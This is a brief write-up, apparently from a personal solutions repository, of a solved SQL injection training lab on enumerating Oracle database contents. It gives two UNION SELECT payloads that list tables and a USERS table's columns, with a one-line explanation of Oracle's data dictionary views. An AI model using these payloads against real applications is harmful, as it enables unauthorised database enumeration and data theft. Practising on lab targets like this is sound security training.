# Lab 10 — SQL Injection: SQL injection attack, listing the database contents on Oracle

**Level:** Practitioner | **Status:** Solved

## Payload

```
' UNION SELECT table_name, NULL FROM all_tables--
' UNION SELECT column_name, NULL FROM all_tab_columns WHERE table_name='USERS'--
```

## Why it worked

Oracle has no `information_schema` — its own data dictionary views (`all_tables`, `all_tab_columns`) serve the same purpose, just under different names.

---

[← Lab 9](./lab-09.md) · [All SQL injection labs](./README.md) · [Lab 11 →](./lab-11.md)
